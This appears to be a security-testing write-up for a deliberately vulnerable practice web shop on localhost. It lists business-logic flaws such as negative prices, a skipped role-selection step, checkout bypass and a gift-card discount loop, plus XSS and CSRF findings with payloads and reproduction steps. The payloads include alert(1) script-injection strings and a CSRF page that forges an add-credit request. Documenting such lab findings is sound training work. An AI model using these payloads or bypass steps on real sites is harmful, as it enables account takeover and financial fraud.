### 1. Excessive trust in client-side controls

**CVSS 3.0:**
`5.4 (AV:N/AC:L/PR:H/UI:N/S:U/C:N/I:H/A:N)`

**Endpoint:** 
`/seller/product`

**Description:** 
The application relies on client-side controls to enforce business logic. A seller can manipulate bypass the client-side controls that restricts a product from being created with a negative value, by intercepting the request due to insufficient server-side controls.

**Method:**
`POST`

**Payload:**
```python
Content-Disposition: form-data; name="price"

-1000
```

**Recreation Flow:** 
1. Authenticate to the application as a fully verified seller.
2. Initiate the creation of a new product and intercept the `POST /seller/product` request using a proxy tool.
3. Modify the `price` form-data parameter in the request to a negative value, such as `-1000`.
4. Forward the request and observe that the application allowed the creation of a negatively priced product.
   
### 2. Authentication bypass via flawed state machine

**CVSS 3.0:**
`8.3 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:L)`

**Endpoint:** 
`/internal/role-select`

**Description:** 
The application improperly manages authentication state. Role assignment occur only after going through the role selector flow at `/internal/role-select`. If a user instead drops the request, or directly goes to `/internal/dashboard`, the user is considered to be in a pending state. The pending state is handled properly by the security controls, allowing for escalated privileges.

**Method:**
`POST`

**Payload:**
N/A

**Recreation Flow:** 
1. Authenticate to the application using a privileged internal account such as a Moderator via `/internal/login`.
2. After successful authentication, observe the redirection to `/internal/role-select`.
3. Intercept or prevent the request to `/internal/role-select` from completing by using a proxy tool like Burp Suite.
4. Manually navigate to `/internal/dashboard`.
5. Observe that the account is treated as being in a `Pending` state.
6. Verify that functionality intended for a more privileged role such as Support is accessible despite the role selection step not being completed.
   
### 3. Insufficient workflow validation

**CVSS 3.0:**
`6.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N)`

**Endpoint:** 
`/cart/checkout?order=true`

**Description:** 
The application does not properly enforce the intended checkout workflow on the server side. By directly manipulating the request and accessing the final checkout step `/cart/checkout?order=true`, an attacker can bypass validation checks that would normally prevent the purchase, such as verifying sufficient account balance.

**Method:**
`GET`

**Payload:**
N/A

**Recreation Flow:** 
1. Authenticate to the application using a customer account via `/customer/login`.
2. Add items to the cart such that the cost exceeds the available account balance.
3. Proceed to checkout and observe that the application correctly prevents the purchase with an `Insufficient funds` error.
4. Change the URL to the last checkout step at `/cart/checkout?order=true`, bypassing the normal checkout flow.
5. Observe that the application processes the order without revalidating the account balance, resulting in a successful purchase and a negative account balance.
   
### 4. Infinite money logic flaw

**CVSS 3.0:**
`6.5 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N)`

**Endpoint:** 
`/cart/checkout`

**Description:** 
The application contains a business logic flaw that allows discount codes to be applied to gift card purchases without restriction. Because gift cards retain their full face value upon redemption, an attacker can purchase them at a discounted price and later redeem them for their original value.

**Method:**
`POST`

**Payload:**
N/A

**Recreation Flow:** 
1. Login with a customer account at `/customer/login`.
2. Add a MengskMart Gift Card worth $10 to the cart.
3. During checkout, apply the discount code `NEWS20` and observe the price is reduced to $8.
4. Complete the Gift Card purchase.
5. Redeem the generated gift card at `/customer/profile#gift-cards`.
6. Observe that Gift Card that was purchased for $8 generated the full $10, enabling repeated abuse.
## XSS & CSRF

### 1. Reflected XSS into HTML context with nothing encoded

**Endpoint:** 
`/`

**Description:** 
Reflected XSS occurs when user-supplied input is reflected back in the response without proper sanitization or output encoding, allowing an attacker to execute arbitrary JavaScript in the victim's browser by crafting a malicious link.

The `q` query parameter at the root endpoint is reflected directly into the HTML response without any encoding, allowing for the injection of arbitrary script tags.

**Method:**
`GET`

**Payload:**
`?q=<script>alert(1)</script>`

**Recreation Flow:** 
1. Navigate to `http://localhost/?q=<script>alert(1)</script>`
2. Observe the triggered JavaScript payload leading to an alert window.
### 2. Stored XSS into HTML context with nothing encoded

**Endpoint:** 
`/product/X`

**Description:** 
Stored XSS occurs when user-supplied input is persisted on the server and later rendered back to other users without proper sanitization or output encoding, allowing arbitrary JavaScript to execute in the victim's browser when they access the affected resource.

Both the user's full name and product comments are stored server-side and reflected back into the HTML response without encoding, allowing an attacker to deliver a payload that executes for any user viewing the affected product page.

**Method:**
`POST`

**Payload:**
`<img src=x onerror=alert(1)>`

**Recreation Flow:** 
1. Navigate to `http://localhost/customer/register`.
2. Register a new user with the full name of `<img src=x onerror=alert(1)>`.
3. Authenticate with the created user at `http://localhost/customer/login`.
4. Navigate to any product, such as `http://localhost/product/1`.
5. Leave a comment with the payload: `<img src=x onerror=alert(1)>`.
6. Observe that the payload triggers an alert every time the specific product page is opened.
### 3. DOM XSS in document.write sink using source location.search

**Endpoint:** 
`/careers/thanks`

**Description:** 
DOM XSS occurs when client-side JavaScript reads attacker-controlled data from a source such as `location.search` and passes it to a dangerous sink like `document.write` without sanitization, allowing script execution in the victim's browser.

The `/careers/thanks` page reads the `name` query parameter directly from `location.search` and writes it unmodified into the DOM via `document.write`, allowing the injection of arbitrary HTML and JavaScript.

**Method:**
`GET`

**Payload:**
`?name=<img src=x onerror=alert(1)>`

**Recreation Flow:** 
1. Navigate to: `http://localhost/careers/thanks?name=<img src=x onerror=alert(1)>`.
2. Observe the triggered JavaScript payload leading to an alert window.
### 4. DOM XSS in document.write sink using source location.search inside a select element

**Endpoint:** 
`/seller/dashboard`

**Description:** 
DOM XSS occurs when client-side JavaScript reads attacker-controlled data from a source such as `location.search` and passes it to a dangerous sink like `document.write` without sanitization, allowing script execution in the victim's browser.

The `sort` parameter on the seller dashboard is read from `location.search` and inserted into a `<select>` element via `document.write`. By closing the select tag, the attacker can introduce executable markup such as an `<img>` tag with an `onerror` handler.

**Method:**
`GET`

**Payload:**
`?sort=</select><img src=x onerror=alert(1)>`

**Recreation Flow:** 
1. Authenticate with a fully verified seller at: `http://localhost/seller/login`.
2. Make sure a product owned by the seller has been bought to unluck sales history features.
3. Navigate to `http://localhost/seller/dashboard?sort=</select><img src=x onerror=alert(1)>`.
4. Observe the triggered JavaScript payload leading to an alert window.
### 5. Reflected XSS with some SVG markup allowed

**Endpoint:** 
`/tracking`

**Description:** 
Reflected XSS occurs when user-supplied input is reflected back in the response without proper sanitization or output encoding, allowing an attacker to execute arbitrary JavaScript in the victim's browser by crafting a malicious link.

The `/tracking` endpoint filters out standard XSS payloads but permits SVG markup, allowing an attacker to achieve JavaScript execution via the `<set>` element and its `onend` handler once the animation duration expires.

**Method:**
`GET`

**Payload:**
`#MM<svg><set dur=0.1s onend=alert(1)>`

**Recreation Flow:** 
1. Navigate to: `http://localhost/tracking/%23MM%3Csvg%3E%3Cset%20dur%3D0.1s%20onend%3Dalert(1)%3E`
2. Observe the triggered JavaScript payload leading to an alert window.
### 6. Stored DOM XSS

**Endpoint:** 
`/seller/dashboard` (injection)
`/customer/profile#wishlist` (trigger)

**Description:** 
Stored DOM XSS occurs when attacker-controlled data is persisted on the server and later read into a dangerous client-side sink, allowing JavaScript execution when a victim accesses the affected resource.

A product name submitted by a seller via the seller dashboard is later rendered into a client-side sink on the customer's wishlist page without proper sanitization. The HTML-encoded payload is decoded back into a string context where it breaks out of a JavaScript expression, allowing arbitrary script execution in the customer's browser.

**Method:**
`POST` (injection)
`GET` (trigger)

**Payload:**
`&#39;-alert(1)-&#39;`

**Recreation Flow:** 
1. Authenticate with a fully verified seller at: `http://localhost/seller/login`.
2. Navigate to `http://localhost/seller/dashboard`.
3. Create a new product with the product name: `&#39;-alert(1)-&#39;`
4. Logout from the seller and authenticate with a customer at `/customer/login`.
5. Click on the created product and press Add to Wishlist.
6. Navigate to `http://localhost/customer/profile#wishlist`.
7. Add the product to the cart from the wishlist section.
8. Observe the triggered JavaScript payload leading to an alert window.
### 7. CSRF where token validation depends on token being present

**Endpoint:** 
`/internal/customer/add-credit`

**Description:** 
CSRF occurs when an application performs state-changing actions based solely on the presence of a valid session cookie, without verifying that the request was intentionally initiated by the user. In this case, the application validates the CSRF token only when it is included in the request, meaning the token check can be bypassed entirely by omitting the parameter.

The `/internal/customer/add-credit` endpoint accepts requests without a CSRF token, allowing an attacker to forge cross-origin requests that modify customer account balances using only the internal user's session cookie. Combined with the `Remember me` functionality, this enables persistent abuse without requiring the victim to actively re-authenticate.

**Method:**
`POST`

**Payload:**
```HTML
<html>
<head>
  <title>Hello!</title>
</head>
<body>
  <script>
  window.location = "http://localhost/internal/customer/add-credit?username=<test-account>&amount=1";
  </script>
</body>
</html>
```

**Recreation Flow:** 
1. Create a customer test account at `http://localhost/customer/register`.
2. Authenticate at `http://localhost/internal/login` with an internal support account and the box `Remember me` ticked in.
3. Create an html file called `index.html` which contains the above payload.
4. Update the `index.html` username parameter value to be the previously created test account.
5. Host the html file at another site to simulate cross-site request. An example being `python -m http.server 9999`. (Note if the main application is ran locally, a different domain must be used to simulate the attack. Setting 127.0.0.1 in `/etc/hosts` to attacker-site is one option.)
6. Go to the newly hosted file at `http://localhost:9999` or `http://attacker-site:9999`.
7. Observe the forced redirection to `http://localhost/internal/customer/add-credit`, and that 1 dollar has been added to the test account. 
